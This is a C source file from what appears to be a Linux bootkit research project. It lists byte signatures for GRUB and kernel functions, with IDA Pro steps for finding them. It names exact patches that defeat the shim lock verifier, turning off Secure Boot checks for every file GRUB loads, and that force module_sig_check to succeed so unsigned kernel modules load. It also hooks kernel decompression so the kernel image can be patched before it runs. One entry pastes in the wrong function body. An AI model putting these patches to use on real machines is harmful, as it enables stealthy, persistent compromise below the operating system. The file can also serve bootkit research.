// --------------------------------------------------------------------------------------------------------------------------------------------
// --------------------------------------------------------------------------------------------------------------------------------------------



/**
	@file

	Utils Signatures
**/



// START -> GLOBAL VARIABLES ------------------------------------------------------------------------------------------------------------------
// START -> GLOBAL VARIABLES ------------------------------------------------------------------------------------------------------------------



// --------------------------------------------------------------------------------------------------------------------------------------------
// GRUBX64.EFI
// --------------------------------------------------------------------------------------------------------------------------------------------



/**
	Signature for [grubx64] grub_efi_start_image

	grub_efi_start_image is responsible for launching a loaded EFI image by invoking the UEFI Boot Services StartImage() call. It acts as the bridge between GRUB's internal image loader and the UEFI firmware, transferring execution control to the target EFI binary. This function is a ke interception point for controlling which images GRUB is allowed to execute during the boot chain.

	Signature bytes:
		48 89 F9 49 89 D0

	References:
		grub-core/kern/efi/efi.c
		https://git.savannah.gnu.org/cgit/grub.git/tree/grub-core/kern/efi/efi.c

	Function:
		grub_efi_status_t
		grub_efi_start_image (grub_efi_handle_t image_handle, grub_efi_uintn_t *exit_data_size, grub_efi_char16_t **exit_data)
		{
		if (override_loader != NULL)
			return override_loader->start_image (image_handle, exit_data_size, exit_data);
		return grub_efi_system_table->boot_services->start_image (image_handle, exit_data_size, exit_data);
		}

	Pseudocode:
		__int64 __fastcall sub_63FF(__int64 a1, __int64 a2)
		{
		__int64 v2; // rdi
		__int64 v3; // rsi

		if ( qword_1CF38 )
			return (*(__int64 (__fastcall **)(__int64, __int64, __int64))(qword_1CF38 + 8))(v2, v3, a2);
		else
			return (*(__int64 (__fastcall **)(__int64, __int64, __int64))(*(_QWORD *)(qword_1CF28 + 96) + 208LL))(v2, v3, a2);
		}

	This byte pattern marks the function prologue for grub_efi_start_image inside grubx64.efi.

	To locate and verify this:

		1. Mount the EFI System Partition and retrieve the active grubx64.efi binary:

			- Identify the ESP device node:
				lsblk -o NAME,PARTTYPE,MOUNTPOINT
				# Look for the partition with PARTTYPE c12a7328-f81f-11d2-ba4b-00a0c93ec93b
			- Mount the ESP if not already mounted:
				sudo mount /dev/sdXN /mnt/esp
			- Locate the GRUB EFI binary in use:
				ls /mnt/esp/EFI/
				# Common path: /mnt/esp/EFI/ubuntu/grubx64.efi
			- Copy the binary to your working directory:
				mkdir -p ~/research/
				cd ~/research/
				cp /mnt/esp/EFI/ubuntu/grubx64.efi ~/research/grubx64.efi
			- Verify it is a PE32+ EFI executable:
				file ~/research/grubx64.efi
				# Expected: PE32+ executable (EFI application) x86-64
			- Compute a hash to track the exact build:
				sha256sum ~/research/grubx64.efi

		2. Import the binary into IDA Pro:

			- Open IDA Pro and select File -> New
			- Choose the grubx64.efi binary
			- Set the file type to Portable Executable (PE), explicitly choose PE64 / AMD64
			- When prompted, accept the default loading options
			- Allow auto-analysis to complete before proceeding

		3. Search for the byte pattern inside IDA Pro:

			- Open the Search menu and select Sequence of bytes... (or press Alt + B)
			- In the search dialog:
				Enter the pattern: 48 89 F9 49 89 D0
				Select direction: Down
				Check: Find all occurrences
				Check: Match case
				Check: Hex
			- Click OK and review the results window

		4. Identify the correct match:

			- The first occurrence of this sequence at the start of a function boundary corresponds to grub_efi_start_image.
			- If symbols are stripped, cross-reference the function by locating calls to EFI_BOOT_SERVICES.StartImage (offset x in the gBS table - https://uefi.org/specs/UEFI/2.11/04_EFI_System_Table.html) and tracing back to the caller.

		5. Confirm the function against a symbol-bearing build:

			- If you have compiled GRUB from source with debug flags (-O0 -g -fno-omit-frame-pointer), the build process produces intermediate ELF objects that retain full symbol information.
			- The most useful artifact is grub-core/kernel.img, the unlinked ELF kernel image:
				file ~/src/grub/grub-core/kernel.img
				# Expected: ELF 64-bit LSB executable or relocatable, x86-64
			- Load kernel.img into IDA Pro or Ghidra and search for grub_efi_start_image by name.
			- Because symbols are present, the function will be identified automatically.
			- Navigate to the function prologue.
			- Use the symbol build to understand the function structure and logic, and confirm that the matched location in grubx64.efi corresponds to the same function by comparing the overall call graph and the presence of the gBS->StartImage invocation.

		6. Patching this function allows interception of any EFI image launch initiated by GRUB, enabling filtering or redirection of the boot target before execution is transferred.
**/
STATIC CONST UINT8 Global_UtilsSignatures_Signature_Grubx64_GrubEfiStartImage[] = {
	0x48, 0x89, 0xF9, 0x49, 0x89, 0xD0
};



/**
	Signature for [grubx64] grub_verifiers_open

	grub_verifiers_open is the entry point of GRUB's verifier framework. It is called every time GRUB opens a file for loading (kernel, initrd, modules) and is responsible for invoking the registered verifier chain on that file. In a Secure Boot environment, the verifier registered at this point is the shim lock verifier (grub_shim_lock_verifier), injected by shim to enforce signature verification of every file GRUB loads against the MOK/UEFI key database. Patching this function bypasses the shim lock verifier entirely, GRUB will open and load files without invoking any signature check, regardless of Secure Boot state.

	Signature bytes:
		8B 75 BC 48 8D 4D C4 48 8D 55 C8 4C 89 E7

	String:
		verification requested but nobody cares

	References:
		grub-core/kern/verifiers.c
		https://git.savannah.gnu.org/cgit/grub.git/tree/grub-core/kern/verifiers.c

	Function:
		grub_efi_status_t
		grub_efi_start_image (grub_efi_handle_t image_handle, grub_efi_uintn_t *exit_data_size, grub_efi_char16_t **exit_data)
		{
			if (override_loader != NULL)
				return override_loader->start_image (image_handle, exit_data_size, exit_data);
			return grub_efi_system_table->boot_services->start_image (image_handle, exit_data_size, exit_data);
		}

	This byte pattern / string lands inside the body of grub_verifiers_open, not at its prologue. Boot_UtilsAddress_FindStartAddressLinux is used to walk backwards from the match to the function entry point before the patch is applied.

	To locate and verify this:

		1. Retrieve and import grubx64.efi into IDA Pro as described in the grub_efi_start_image entry.

		2. Search for the byte pattern or the embedded string inside IDA Pro:

			Option A - Sequence of bytes (Alt + B):
				- Open the Search menu and select Sequence of bytes...
				- In the search dialog:
					Enter the pattern: 8B 75 BC 48 8D 4D C4 48 8D 55 C8 4C 89 E7
					Select direction: Down
					Check: Find all occurrences
					Check: Match case
					Check: Hex
				- Click OK and review the results window

			Option B - String search (Alt + T):
				- Open the Search menu and select Text...
				- In the search dialog:
					Enter the string: verification requested but nobody cares
					Select direction: Down
					Check: Find all occurrences
					Check: Match case
				- Click OK and review the results window

		3. Identify the correct match:

			- The match should fall inside a function that iterates a list of verifiers.
			- Cross-reference by searching for calls to grub_shim_lock_verifier or by locating the grub_file_verifiers list and tracing its consumers.

		4. Confirm the function against a symbol-bearing build:

			- Build GRUB from source with debug flags and load grub-core/kernel.img into IDA Pro or Ghidra.
			- Search for grub_verifiers_open by name, or locate it by searching for the string, and compare the function structure and the verifier list iteration pattern against the stripped binary.

		5. Patching grub_verifiers_open with mov rax,rdi; ret makes it unconditionally return the file pointer passed in rdi, bypassing all registered verifiers including the shim lock verifier, effectively disabling Secure Boot enforcement for every file GRUB loads.
**/
STATIC CONST UINT8 Global_UtilsSignatures_Signature_Grubx64_GrubVerifiersOpen[] = {
	0x8B, 0x75, 0xBC, 0x48, 0x8D, 0x4D, 0xC4, 0x48, 0x8D, 0x55, 0xC8, 0x4C, 0x89, 0xE7
};



// --------------------------------------------------------------------------------------------------------------------------------------------
// VMLINUZ
// --------------------------------------------------------------------------------------------------------------------------------------------



/**
	Signature for [vmlinuz] zstd_decompress_dctx

	zstd_decompress_dctx is the main ZSTD decompression function called by the vmlinuz decompression stub to decompress the embedded vmlinux image into memory. It receives a pre-initialised ZSTD decompression context, a destination buffer, its capacity, a source buffer, and the compressed source size. On success it returns the number of bytes written to the destination buffer. Hooking this function gives us access to the fully decompressed vmlinux image in memory before any kernel code has executed, providing a clean window to scan and patch the kernel image (module signature bypass, version string branding, etc.) without touching any signed on-disk artifact.

	Signature bytes:
		48 89 34 24 E8 D5 A9 FF FF 31 C0
		(The signature will differ between kernel builds)

	String:
		ZSTD decompressor ran out of memory

	References:
		lib/zstd/zstd_decompress_module.c
		https://github.com/torvalds/linux/blob/master/lib/zstd/zstd_decompress_module.c

	Function:
		size_t zstd_decompress_dctx(zstd_dctx *dctx, void *dst, size_t dst_capacity, const void *src, size_t src_size)
		{
			return ZSTD_decompressDCtx(dctx, dst, dst_capacity, src, src_size);
		}

	This byte pattern lands inside the body of zstd_decompress_dctx. Boot_UtilsAddress_FindStartAddressLinux is used to walk backwards from the match to the function entry point before the hook is installed.

	To locate and verify this:

		1. Extract the vmlinuz decompression stub:

			- Obtain the vmlinuz from the boot partition:
				cp /boot/vmlinuz-$(uname -r) ~/research/vmlinuz
			- Extract the embedded compressed vmlinux using extract-vmlinux:
				scripts/extract-vmlinux ~/research/vmlinuz > ~/research/vmlinux

		2. Import vmlinuz into IDA Pro as a raw binary:

			- Open IDA Pro and select File -> New
			- Choose the vmlinuz binary

		3. Search for the byte pattern inside IDA Pro:

			Option A - Sequence of bytes (Alt + B):
				- Open the Search menu and select Sequence of bytes...
				- In the search dialog:
					Enter the pattern: 48 89 34 24 E8 D5 A9 FF FF 31 C0
					Select direction: Down
					Check: Find all occurrences
					Check: Match case
					Check: Hex
				- Click OK and review the results window

			Option B - String search (Alt + T):
				- Open the Search menu and select Text...
				- In the search dialog:
					Enter the string: ZSTD decompressor ran out of memory
					Select direction: Down
					Check: Find all occurrences
					Check: Match case
				- Click OK and review the results window

		4. Identify the correct match:

			- The match should fall inside a function that sets up a ZSTD_DCtx and calls through to the core ZSTD decompressor. Look for the characteristic pattern of workspace initialisation followed by a large decompression dispatch call.

		5. Confirm against kernel source:

			- Produce a vmlinux with DWARF symbols. Load it into IDA Pro or Ghidra and locate zstd_decompress_dctx by name.
			- Compare the function structure against the stripped stub to confirm the match.

		6. Hooking this function intercepts the decompressed vmlinux image at the earliest possible moment, before any kernel initialisation code has run, providing a reliable patching window.
**/
// 6.17.0-19
STATIC CONST UINT8 Global_UtilsSignatures_Signature_Vmlinuz_ZstdDecompressDctx[] = {
	0x48, 0x89, 0x34, 0x24, 0xE8, 0xD5, 0xA9, 0xFF, 0xFF, 0x31, 0xC0
};



/**
	Signature for [vmlinuz] __unzstd

	__unzstd is the higher-level ZSTD wrapper in the vmlinuz decompression stub. It is called before zstd_decompress_dctx and is responsible for setting up the decompression context and dispatching to the core decompressor. It accepts a streaming interface (fill/flush callbacks) or operates in direct buffer mode when both callbacks are NULL, which is the case during normal kernel boot.

	Signature bytes:
		89 F4 55 48 89 FD 53 48 83 EC 48 48 83 3D 6D F9 01 00 00
		(The signature will differ between kernel builds)

	References:
		lib/decompress_unzstd.c
		https://github.com/torvalds/linux/blob/master/lib/decompress_unzstd.c

	Function:
		static int INIT __unzstd(unsigned char *in_buf, long in_len, long (*fill)(void*, unsigned long), long (*flush)(void*, unsigned long), unsigned char *out_buf, long out_len, long *in_pos, void (*error)(char *x))
		...

	This byte pattern lands at or very near the function prologue of __unzstd. Boot_UtilsAddress_FindStartAddressLinux is used to resolve the exact entry point.

	To locate and verify this:

		1. Retrieve vmlinuz and load it into IDA Pro as a raw x86-64 binary as described in the zstd_decompress_dctx entry.

		2. Search for the byte pattern inside IDA Pro:

			- Open the Search menu and select Sequence of bytes... (or press Alt + B)
			- In the search dialog:
				Enter the pattern: 89 F4 55 48 89 FD 53 48 83 EC 48 48 83 3D 6D F9 01 00 00
				Select direction: Down
				Check: Find all occurrences
				Check: Match case
				Check: Hex
			- Click OK and review the results window

		3. Identify the correct match:

			- The match should fall at the prologue of a function that sets up a stack frame, checks a global initialisation flag, and eventually calls zstd_decompress_dctx. The function will also reference a large workspace buffer sized for the ZSTD decompression context.

		4. Confirm against kernel source:

			- Produce a vmlinux with DWARF symbols. Load it into IDA Pro or Ghidra and locate __unzstd by name.
			- Compare the function structure against the stripped stub to confirm the match.

		5. Hooking __unzstd provides an earlier interception point than zstd_decompress_dctx and is useful as a fallback when the inner decompressor pattern is unavailable or has changed.
**/
// 6.17.0-19
STATIC CONST UINT8 Global_UtilsSignatures_Signature_Vmlinuz_Unzstd[] = {
	0x89, 0xF4, 0x55, 0x48, 0x89, 0xFD, 0x53, 0x48, 0x83, 0xEC, 0x48, 0x48, 0x83, 0x3D, 0x6D, 0xF9, 0x01, 0x00, 0x00
};



// --------------------------------------------------------------------------------------------------------------------------------------------
// VMLINUX
// --------------------------------------------------------------------------------------------------------------------------------------------



/**
	Signature for [vmlinux] module_sig_check

	module_sig_check is called by the kernel module loader for every LKM before it is allowed to load. It verifies the module's appended signature against the keys in the kernel's trusted keyring (.system_keyring / .platform_keyring / .machine_keyring depending on kernel configuration) and returns 0 on success or a negative errno on failure. Patching this function bypasses kernel module signature enforcement entirely, the loader will accept any LKM regardless of whether it carries a valid signature, an invalid signature, or none at all, even with CONFIG_MODULE_SIG_FORCE enabled.

	Signature bytes:
		48 89 E5 41 54 53 48 89 FB 48 8B 7F 10 74 3B 49 C7 C4 60 58 DA 82
		(The signature will differ between kernel builds)

	String:
		module with unavailable key

	References:
		kernel/module/signing.c
		https://github.com/torvalds/linux/blob/master/kernel/module/signing.c

	Function:
		int module_sig_check(struct load_info *info, int flags)
		{
			int err = -ENODATA;
			const char *reason;
			const void *mod = info->hdr;
			...
			err = mod_verify_sig(mod, info);
			...
			if (is_module_sig_enforced()) {
				pr_notice("Loading of %s is rejected\n", reason);
				return -EKEYREJECTED;
			}
			return security_locked_down(LOCKDOWN_MODULE_SIGNATURE);
		}

	This byte pattern lands at the function prologue of module_sig_check inside the decompressed vmlinux. Boot_UtilsAddress_FindStartAddressLinuxKernel is used to walk backwards from the match to the exact entry point before the inline patch is applied.

	To locate and verify this:

		1. Extract the decompressed vmlinux from the running kernel or from a build:

			- Extract from vmlinuz using extract-vmlinux:
				scripts/extract-vmlinux /boot/vmlinuz-$(uname -r) > ~/research/vmlinux
			- Verify the result is an ELF64 binary:
				file ~/research/vmlinux
				# Expected: ELF 64-bit LSB executable, x86-64, statically linked

		2. Import vmlinux into IDA Pro:

			- Open IDA Pro and select File -> New
			- Choose the vmlinux binary

		3. Search for the byte pattern inside IDA Pro:

			Option A - Sequence of bytes (Alt + B):
				- Open the Search menu and select Sequence of bytes...
				- In the search dialog:
					Enter the pattern: 48 89 E5 41 54 53 48 89 FB 48 8B 7F 10 74 3B 49 C7 C4 60 58 DA 82
					Select direction: Down
					Check: Find all occurrences
					Check: Match case
					Check: Hex
				- Click OK and review the results window

			Option B - String search (Alt + T):
				- Open the Search menu and select Text...
				- In the search dialog:
					Enter the string: module with unavailable key
					Select direction: Down
					Check: Find all occurrences
					Check: Match case
				- Click OK and review the results window

		4. Identify the correct match:

			- On a stripped binary, the match should fall at the prologue of a function that calls mod_verify_sig. Cross-reference by locating the string "module with unavailable key" in the rodata section and tracing back to its referencing function, which will be module_sig_check.

		5. Confirm against a symbol-bearing build of the same kernel version:

			- On Ubuntu/Debian, the debug symbols package for the running kernel can be installed directly:
				sudo apt install linux-image-$(uname -r)-dbgsym
				# The unstripped vmlinux with DWARF symbols will be placed at:
				# /usr/lib/debug/boot/vmlinux-$(uname -r)
			- On Fedora/RHEL:
				sudo dnf debuginfo-install kernel-$(uname -r)
				# Unstripped vmlinux at: /usr/lib/debug/lib/modules/$(uname -r)/vmlinux

			- Load the symbol-bearing vmlinux into IDA Pro or Ghidra alongside your stripped target:
				- In IDA Pro, open the debug vmlinux, module_sig_check will appear by name in the Names window (Shift+F4).
				- Compare the prologue sequence and the mod_verify_sig call pattern against your target.

		6. Patching module_sig_check with xor eax,eax; ret makes it unconditionally report success, enabling unsigned LKM loading without any further userspace configuration, even with CONFIG_MODULE_SIG_FORCE enabled and Secure Boot active.
**/
// 6.17.0-19
STATIC CONST UINT8 Global_UtilsSignatures_Signature_Vmlinux_ModuleSigCheck[] = {
	0x48, 0x89, 0xE5, 0x41, 0x54, 0x53, 0x48, 0x89, 0xFB, 0x48, 0x8B, 0x7F, 0x10, 0x74, 0x3B, 0x49, 0xC7, 0xC4, 0x60, 0x58, 0xDA, 0x82
};



// --------------------------------------------------------------------------------------------------------------------------------------------
// NOTE
// --------------------------------------------------------------------------------------------------------------------------------------------



// --------------------------------------------------------------------------------------------------------------------------------------------
// SIGNATURE STABILITY - KERNEL AND GRUB
//
// All signatures in this file are version-specific. They encode byte sequences from the compiled function bodies of grubx64.efi, vmlinuz, and vmlinux. Any package update that recompiles these binaries will change those byte sequences and invalidate the signatures, causing the bootkit to fail silently (hooks not firing, patterns not found, kernel boots unpatched).
//
// This is expected and normal. Once you have built your own bootkit you know exactly why something stopped working, and fixing it is just reverse engineering the new binary and updating the arrays above. After doing this a few times the process becomes fast and intuitive.
//
//
// DIAGNOSING A REGRESSION
//
//   If the bootkit was working previously and has stopped, check whether the kernel or GRUB were updated since the signatures were last derived:
//
//   # Check the currently running kernel version
//   uname -r
//
//   # Check recent kernel and grub update history
//   grep -E "linux-image|grub" /var/log/apt/history.log | tail -20
//
//
// RE-DERIVING SIGNATURES
//
//   The research environment setup script at:
//       https://github.com/TheMalwareGuardian/Bootkits-Rootkits-Development-Environment
//
//   automates the extraction step. It identifies the currently booting grubx64.efi and vmlinuz, decompresses the vmlinux payload, and optionally pulls the matching debug symbol package so you have both the stripped target and a symbol-bearing reference side by side in IDA Pro or Ghidra. Run that script first to get the files you need before opening IDA.
//
//   Each signature entry in this file documents a reference string that appears near the target function. Use IDA's text search (Alt+T) to find the string, follow the xref into the function body, navigate to the prologue, and copy a new stable byte sequence.
// --------------------------------------------------------------------------------------------------------------------------------------------



// --------------------------------------------------------------------------------------------------------------------------------------------
// --------------------------------------------------------------------------------------------------------------------------------------------
